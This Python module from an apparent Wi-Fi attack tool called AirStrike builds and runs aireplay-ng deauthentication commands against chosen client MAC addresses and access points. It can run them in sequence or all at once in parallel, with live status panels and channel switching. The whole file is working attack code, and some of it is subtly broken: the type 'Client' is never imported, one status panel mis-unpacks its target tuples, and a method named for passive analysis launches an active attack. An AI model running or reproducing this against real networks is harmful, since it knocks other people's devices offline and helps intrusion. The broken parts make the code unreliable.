"""Deauthentication attack execution for AirStrike.

Aireplay-ng command building and the synchronous/asynchronous
deauth runners used by the client-discovery, host-discovery and
client-monitoring flows.
"""

import shutil
from typing import List, Tuple

from rich.live import Live
from rich.text import Text

from airstrike.ui.banner import print_section_header

class DeauthAttackMixin:
    """Deauth attack runner behaviour."""

    def _run_monitor_deauth_async(self, targets) -> None:
        """Run deauth attacks on all targets simultaneously (parallel
        aireplay-ng processes) without taking over the console.

        Unlike :meth:`_run_deauth_async` there is no Live status panel,
        so this is safe to call while the monitoring live display is
        active. Each attack's completion is reported through the normal
        prompt messages.
        """
        import subprocess
        import threading

        processes = []
        for client_mac, count in targets:
            self.prompts.show_info(
                f"Launching deauth attack on {client_mac} ({count} packets)..."
            )
            try:
                process = subprocess.Popen(
                    self._build_deauth_args(client_mac, count),
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0,
                )
                processes.append((client_mac, process))
            except FileNotFoundError:
                self.prompts.show_error(
                    "aireplay-ng not found. Install aircrack-ng package."
                )
                for _, proc in processes:
                    proc.terminate()
                return
            except Exception as e:
                self.prompts.show_error(
                    f"Error launching aireplay-ng for {client_mac}: {e}"
                )

        def _run_one(client_mac: str, proc) -> None:
            try:
                returncode, _lines = self._stream_deauth_output(
                    proc, stream=False, on_progress=lambda message: None
                )
            except Exception as e:
                returncode = -1
            if returncode == 0:
                self.prompts.show_success(f"Deauth attack on {client_mac} completed")
            else:
                self.prompts.show_error(
                    f"Deauth attack on {client_mac} failed (exit code: {returncode})"
                )

        threads = [
            threading.Thread(target=_run_one, args=(client_mac, proc), daemon=True)
            for client_mac, proc in processes
        ]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

    def _choose_attack_mode(self, num_targets: int) -> bool:
        """Ask sync/async when several targets are attacked at once.

        Returns True for asynchronous (simultaneous) attacks. Mirrors the
        choice offered by the existing deauthentication attack flow; a
        single target always runs synchronously and Ctrl+C/Ctrl+D at the
        prompt falls back to the synchronous default.
        """
        if num_targets <= 1:
            return False
        self.console.print()
        self.prompts.show_info(
            f"{num_targets} targets selected. Choose attack mode:"
        )
        self.console.print("  [cyan]1.[/cyan] Synchronous — one client at a time (sequential)")
        self.console.print("  [cyan]2.[/cyan] Asynchronous — all clients attacked simultaneously")
        try:
            answer = self.prompts.get_input("Attack mode", default="1").strip()
        except (KeyboardInterrupt, EOFError):
            self.prompts.show_info("No choice made — using synchronous mode.")
            return False
        if answer == "2":
            return True
        return False

    def _send_monitor_deauth(self, targets: List[Tuple[str, int]]) -> None:
        """Send one user-confirmed burst of deauth frames to the target MACs.

        Reuses the existing aireplay-ng attack functions; the number of
        frames per target comes from the parsed packet-count setting.
        ``targets`` is a list of (client_mac, packet_count) pairs.
        """
        if not self.selected_network:
            self.prompts.show_error("No network selected")
            return

        self.prompts.show_info(f"Target BSSID: {self.selected_network.bssid}")
        self.prompts.show_info(f"Channel: {self.selected_network.channel}")

        # Ensure we're on the right channel
        import subprocess
        try:
            subprocess.run(
                ["iw", "dev", self.monitor_interface, "set", "channel",
                 str(self.selected_network.channel)],
                check=True, capture_output=True,
            )
        except subprocess.CalledProcessError as e:
            self.prompts.show_warning(f"Failed to set channel: {e}")

        # Monitoring deauth is purely asynchronous: all targets are
        # attacked simultaneously.
        self._run_monitor_deauth_async(targets)

    def run_passive_analysis(self, selection, clients: List[Client]) -> None:
        """Run deauthentication attack on selected clients using aireplay-ng."""
        print_section_header(self.console, "DEAUTHENTICATION ATTACK")
        
        # Build list of (client_mac, count) from selection
        targets = []
        for item in selection.items:
            client = next((c for c in clients if c.client_id == item.index), None)
            if client:
                targets.append((client.station_mac, item.count))
            else:
                self.prompts.show_warning(f"Client ID {item.index} not found in current list")
        
        if not targets:
            self.prompts.show_error("No valid clients selected")
            return
        
        self.prompts.show_info(f"Target BSSID: {self.selected_network.bssid}")
        self.prompts.show_info(f"Channel: {self.selected_network.channel}")
        self.console.print()
        
        for client_mac, count in targets:
            self.prompts.show_info(f"Target Client: {client_mac} — {count} deauth burst(s) x 64 frames (default: 1)")
        
        # Ask attack mode when multiple clients are targeted
        attack_async = False
        if len(targets) > 1:
            self.console.print()
            self.prompts.show_info(
                f"{len(targets)} clients selected. Choose attack mode:"
            )
            self.console.print("  [cyan]1.[/cyan] Synchronous — one client at a time (sequential)")
            self.console.print("  [cyan]2.[/cyan] Asynchronous — all clients attacked simultaneously")
            answer = self.prompts.get_input("Attack mode", default="1").strip()
            if answer == "2":
                attack_async = True
        
        if not self.prompts.confirm_action("Proceed with deauthentication attack?"):
            self.prompts.show_info("Attack cancelled")
            return
        
        # Ensure we're on the right channel
        import subprocess
        try:
            subprocess.run(["iw", "dev", self.monitor_interface, "set", "channel", str(self.selected_network.channel)], 
                         check=True, capture_output=True)
        except subprocess.CalledProcessError as e:
            self.prompts.show_warning(f"Failed to set channel: {e}")
        
        if attack_async:
            self._run_deauth_async(targets)
        else:
            self._run_deauth_sync(targets)
        
        self.prompts.show_info("Deauthentication attack complete")

    def _build_deauth_args(self, client_mac: str, count: int) -> list:
        """Build the aireplay-ng command for one client.

        aireplay-ng's stdout is fully buffered when piped, which delays the
        "Sending 64 directed DeAuth ..." progress updates until the buffer
        fills.  Run it through 'stdbuf -o0' (unbuffered) when available so
        packet-sending progress is visible in real time.
        """
        args = [
            "aireplay-ng",
            "-0", str(count),  # deauth count
            "-a", self.selected_network.bssid,
            "-c", client_mac,
            self.monitor_interface
        ]
        if shutil.which("stdbuf"):
            return ["stdbuf", "-o0"] + args
        return args

    def _run_deauth_sync(self, targets) -> None:
        """Run deauth attacks sequentially, streaming aireplay-ng output live."""
        import subprocess
        import time as _time
        
        for client_mac, count in targets:
            self.prompts.show_info(f"Launching deauth attack on {client_mac} ({count} packets)...")
            
            args = self._build_deauth_args(client_mac, count)
            
            try:
                # Run aireplay-ng and stream output
                process = subprocess.Popen(
                    args,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0  # unbuffered
                )
                
                returncode, _ = self._stream_deauth_output(process)
                
                if returncode == 0:
                    self.prompts.show_success(f"Deauth attack on {client_mac} completed")
                else:
                    self.prompts.show_error(f"Deauth attack on {client_mac} failed (exit code: {returncode})")
                    
            except FileNotFoundError:
                self.prompts.show_error("aireplay-ng not found. Install aircrack-ng package.")
                break
            except Exception as e:
                self.prompts.show_error(f"Error running aireplay-ng: {e}")
                break
            
            # Small delay between multiple targets
            import time
            time.sleep(1)

    def _run_deauth_async(self, targets) -> None:
        """Run deauth attacks on all clients simultaneously (parallel processes).

        A live status panel shows the latest aireplay-ng progress update for
        every client at once ("Sending 64 directed DeAuth ... [x|y ACKs]"),
        the same status previously shown per-client in sequential mode.
        """
        import subprocess
        import threading
        
        results = {}  # client_mac -> dict(returncode, lines)
        results_lock = threading.Lock()
        statuses = {client_mac: "starting..." for client_mac, _ in targets}
        statuses_lock = threading.Lock()
        processes = []
        
        # Launch all aireplay-ng processes first, then drain their output
        # in parallel threads.
        for client_mac, count in targets:
            self.prompts.show_info(f"Launching deauth attack on {client_mac} ({count} packets)...")
            try:
                process = subprocess.Popen(
                    self._build_deauth_args(client_mac, count),
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0
                )
                processes.append((client_mac, process))
            except FileNotFoundError:
                self.prompts.show_error("aireplay-ng not found. Install aircrack-ng package.")
                # Clean up any already-launched processes before returning
                for _, proc in processes:
                    proc.terminate()
                return
            except Exception as e:
                self.prompts.show_error(f"Error launching aireplay-ng for {client_mac}: {e}")
        
        def render_status_panel():
            text = Text()
            with statuses_lock:
                for client_mac, _count in targets:
                    status = statuses.get(client_mac, "")
                    text.append(f"  {client_mac}  ", style="cyan")
                    text.append(f"{status}\n", style="dim white")
            return text

        class _StatusPanel:
            """Dynamic renderable: rebuilds the panel on every refresh tick."""

            def __rich_console__(self, console, options):
                yield render_status_panel()

        def _drain(client_mac: str, proc) -> None:
            def on_progress(message: str) -> None:
                with statuses_lock:
                    statuses[client_mac] = message

            try:
                returncode, lines = self._stream_deauth_output(
                    proc, stream=False, on_progress=on_progress
                )
                with results_lock:
                    results[client_mac] = {"returncode": returncode, "lines": lines}
            except Exception as e:
                with results_lock:
                    results[client_mac] = {"returncode": -1, "lines": [f"Error: {e}"]}

        threads = []
        for client_mac, process in processes:
            t = threading.Thread(target=_drain, args=(client_mac, process), daemon=True)
            t.start()
            threads.append(t)

        live = Live(
            _StatusPanel(),
            console=self.console,
            refresh_per_second=4,
            auto_refresh=True,
        )
        try:
            live.start()
            for t in threads:
                t.join()
        finally:
            live.stop()
        
        # Report results in original target order
        self.console.print()
        for client_mac, _count in targets:
            result = results.get(client_mac)
            if result is None:
                self.prompts.show_error(f"Deauth attack on {client_mac}: no result")
            elif result["returncode"] == 0:
                self.prompts.show_success(f"Deauth attack on {client_mac} completed")
            else:
                self.prompts.show_error(
                    f"Deauth attack on {client_mac} failed "
                    f"(exit code: {result['returncode']})"
                )
            for line in result.get("lines", []) if result else []:
                self.console.print(f"  [dim]{line}[/dim]")

    def _stream_deauth_output(self, process, stream: bool = True, on_progress=None):
        """Read aireplay-ng output, rendering live status or collecting it.

        aireplay-ng uses \\r-separated progress updates ("Sending 64 directed
        DeAuth ... [x|y ACKs]"); those are rendered as a single live status
        line when ``stream=True``.  When ``stream=False`` the latest progress
        update is passed to ``on_progress`` (for multi-target live panels) and
        returned as a final line.

        Returns (returncode, final_lines).
        """
        import time as _time
        last_status = ""
        last_update = 0.0
        buffer = b""
        final_lines = []
        while True:
            ch = process.stdout.read(1)
            if not ch:
                break
            if ch in (b"\r", b"\n"):
                if buffer.strip():
                    decoded = buffer.decode(errors="replace").strip()
                    if ch == b"\r":
                        if stream:
                            # Progress update: overwrite status line (throttled)
                            last_status = decoded
                            now = _time.time()
                            if now - last_update > 0.25:
                                self.console.print(
                                    f"  [dim]{last_status}[/dim]", end="\r")
                                last_update = now
                        else:
                            # Async mode: publish latest progress update
                            last_status = decoded
                            if on_progress is not None:
                                try:
                                    on_progress(decoded)
                                except Exception:
                                    pass
                    else:
                        final_lines.append(decoded)
                buffer = b""
            else:
                buffer += ch
        if buffer.strip():
            final_lines.append(buffer.decode(errors="replace").strip())
        if last_status:
            if stream:
                self.console.print(f"  [dim]{last_status}[/dim]")
            else:
                final_lines.append(last_status)
        
        process.wait()
        return process.returncode, final_lines

    def run_deauth_on_hosts(self, selection_result, clients: List) -> None:
        """Run deauth attack on selected hosts from global discovery."""
        selected_clients = []
        for item in selection_result.items:
            for client in clients:
                if client.client_id == item.index:
                    selected_clients.append((client, item.count))
                    break
        
        if not selected_clients:
            self.prompts.show_error("No valid hosts selected")
            return
        
        # Build BSSID -> channel mapping from host_table networks
        bssid_to_channel = {}
        for net in self.host_table.networks:
            bssid_to_channel[net.bssid.upper()] = net.channel
        
        # Build target list: (client_mac, bssid, count, channel)
        targets = []
        for client, count in selected_clients:
            channel = bssid_to_channel.get(client.bssid.upper(), 0)
            targets.append((client.station_mac, client.bssid, count, channel))
        
        # Prompt for sync vs async execution
        self.console.print()
        self.console.print("[bold]Multi-target deauth execution mode:[/bold]")
        self.console.print("  [cyan]1.[/cyan] Synchronous (sequential) - one target at a time")
        self.console.print("  [cyan]2.[/cyan] Asynchronous (parallel) - all targets simultaneously with live status")
        
        try:
            choice = self.prompts.get_input("Select mode (1/2)", default="2")
        except (KeyboardInterrupt, EOFError):
            return
        
        async_mode = choice != "1"
        
        if not self.prompts.confirm_action("Proceed with deauthentication attack?"):
            self.prompts.show_info("Attack cancelled")
            return
        
        if async_mode:
            self._run_deauth_async_hosts(targets)
        else:
            self._run_deauth_sync_hosts(targets)

    def _build_deauth_args_hosts(self, client_mac: str, bssid: str, count: int) -> list:
        """Build the aireplay-ng command for one client (host discovery flow).
        
        Uses stdbuf -o0 for unbuffered output when available so
        packet-sending progress is visible in real time.
        """
        args = [
            "aireplay-ng",
            "-0", str(count),  # deauth count
            "-a", bssid,
            "-c", client_mac,
            self.monitor_interface
        ]
        if shutil.which("stdbuf"):
            return ["stdbuf", "-o0"] + args
        return args

    def _run_deauth_sync_hosts(self, targets) -> None:
        """Run deauth attacks sequentially, streaming aireplay-ng output live."""
        import subprocess
        import time
        
        for client_mac, bssid, count, channel in targets:
            self.prompts.show_info(f"Launching deauth attack on {client_mac} ({count} packets)...")
            
            # Set channel before deauth
            if channel > 0:
                self._set_channel(channel)
            
            args = self._build_deauth_args_hosts(client_mac, bssid, count)
            
            try:
                # Run aireplay-ng and stream output
                process = subprocess.Popen(
                    args,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0  # unbuffered
                )
                
                returncode, _ = self._stream_deauth_output(process)
                
                if returncode == 0:
                    self.prompts.show_success(f"Deauth attack on {client_mac} completed")
                else:
                    self.prompts.show_error(f"Deauth attack on {client_mac} failed (exit code: {returncode})")
                    
            except FileNotFoundError:
                self.prompts.show_error("aireplay-ng not found. Install aircrack-ng package.")
                break
            except KeyboardInterrupt:
                self.console.print("\n[yellow]Attack interrupted by user[/yellow]")
                # Ensure the process is terminated
                try:
                    process.terminate()
                    process.wait(timeout=2)
                except Exception:
                    pass
                break
            except Exception as e:
                self.prompts.show_error(f"Error running aireplay-ng: {e}")
                break
            
            # Small delay between multiple targets
            time.sleep(1)

    def _run_deauth_async_hosts(self, targets) -> None:
        """Run deauth attacks on all clients simultaneously (parallel processes).
        
        A live status panel shows the latest aireplay-ng progress update for
        every client at once ("Sending 64 directed DeAuth ... [x|y ACKs]"),
        the same status previously shown per-client in sequential mode.
        """
        import subprocess
        import threading
        
        results = {}  # client_mac -> dict(returncode, lines)
        results_lock = threading.Lock()
        statuses = {client_mac: "starting..." for client_mac, _, _, _ in targets}
        statuses_lock = threading.Lock()
        processes = []
        
        # Launch all aireplay-ng processes first
        for client_mac, bssid, count, channel in targets:
            self.prompts.show_info(f"Launching deauth attack on {client_mac} ({count} packets)...")
            try:
                # Set channel before deauth
                if channel > 0:
                    self._set_channel(channel)
                
                process = subprocess.Popen(
                    self._build_deauth_args_hosts(client_mac, bssid, count),
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0
                )
                processes.append((client_mac, process, channel))
            except FileNotFoundError:
                self.prompts.show_error("aireplay-ng not found. Install aircrack-ng package.")
                # Clean up any already-launched processes before returning
                for _, proc, _ in processes:
                    proc.terminate()
                return
            except Exception as e:
                self.prompts.show_error(f"Error launching aireplay-ng for {client_mac}: {e}")
        
        def render_status_panel():
            text = Text()
            with statuses_lock:
                for client_mac, _, channel in targets:
                    status = statuses.get(client_mac, "")
                    text.append(f"  {client_mac} (ch {channel})  ", style="cyan")
                    text.append(f"{status}\n", style="dim white")
            return text

        class _StatusPanel:
            """Dynamic renderable: rebuilds the panel on every refresh tick."""
            def __rich_console__(self, console, options):
                yield render_status_panel()

        def _drain(client_mac: str, proc, channel) -> None:
            def on_progress(message: str) -> None:
                with statuses_lock:
                    statuses[client_mac] = message

            try:
                returncode, lines = self._stream_deauth_output(
                    proc, stream=False, on_progress=on_progress
                )
                with results_lock:
                    results[client_mac] = {"returncode": returncode, "lines": lines}
            except Exception as e:
                with results_lock:
                    results[client_mac] = {"returncode": -1, "lines": [f"Error: {e}"]}

        threads = []
        for client_mac, process, channel in processes:
            t = threading.Thread(target=_drain, args=(client_mac, process, channel), daemon=True)
            t.start()
            threads.append(t)

        live = Live(
            _StatusPanel(),
            console=self.console,
            refresh_per_second=4,
            auto_refresh=True,
        )
        try:
            live.start()
            for t in threads:
                t.join()
        except KeyboardInterrupt:
            # User pressed Ctrl+C - terminate all processes
            self.console.print("\n[yellow]Attack interrupted by user[/yellow]")
            for _, proc, _ in processes:
                try:
                    proc.terminate()
                except Exception:
                    pass
            # Wait for threads to finish
            for t in threads:
                t.join(timeout=2)
        finally:
            live.stop()
        
        # Report results
        self.console.print()
        for client_mac, _, _, _ in targets:
            result = results.get(client_mac, {"returncode": -1, "lines": []})
            if result["returncode"] == 0:
                self.prompts.show_success(f"{client_mac}: Deauth attack completed")
            else:
                self.prompts.show_error(f"{client_mac}: Failed (exit code {result['returncode']})")
                for line in result.get("lines", [])[-5:]:
                    self.console.print(f"  [dim]{line}[/dim]")

    def _set_channel(self, channel: int) -> bool:
        """Set the monitor interface to the specified channel."""
        import subprocess
        try:
            result = subprocess.run(
                ["iw", "dev", self.monitor_interface, "set", "channel", str(channel)],
                capture_output=True,
                timeout=5
            )
            if result.returncode == 0:
                self.console.print(f"[dim]Set channel to {channel}[/dim]")
                return True
            else:
                self.prompts.show_warning(f"Failed to set channel {channel}: {result.stderr.decode().strip()}")
                return False
        except Exception as e:
            self.prompts.show_warning(f"Error setting channel {channel}: {e}")
            return False
